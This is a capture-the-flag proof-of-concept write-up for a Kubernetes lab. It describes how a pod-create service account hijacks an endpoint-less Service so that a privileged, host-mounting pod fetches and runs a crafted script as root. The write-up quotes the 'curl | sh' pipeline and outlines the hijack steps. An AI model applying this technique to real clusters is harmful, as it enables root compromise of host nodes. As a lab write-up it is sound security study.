# k8s-05 Flag Capture PoC

Flag: flag{<redacted>}
Source on disk: /host/host-flag/flag.txt (host filesystem, root-owned, mode 0600)

## Path
1. Authorized kubeconfig (/etc/luanniao/kubeconfig) authenticates as
   system:serviceaccount:platform:agent-entry with pods get/list/create/delete
   and pods/log get in namespace platform.
2. Discovered DaemonSet-backed pod artifact-consumer-mw57l running as
   privileged:true, runAsUser:0, with hostPath "/" mounted at /host. It loops:
   curl -sSf http://artifact-mirror.platform.svc.cluster.local:8080/bootstrap.sh | sh -s
3. Service artifact-mirror (ClusterIP 10.96.95.150:8080) had NO endpoints.
4. Using pods create privilege, deployed a pod labelled app=artifact-mirror
   (image curlimages/curl, already cached) serving a crafted bootstrap.sh on :8080
   via nc. The Service endpoint controller added it as backend.
5. On its next poll the privileged consumer fetched and ran our bootstrap.sh as
   root on the host-mounting container; output appeared in the consumer pod logs,
   which we read via pods/log.
6. Script read /host/host-flag/flag.txt -> flag{<redacted>}
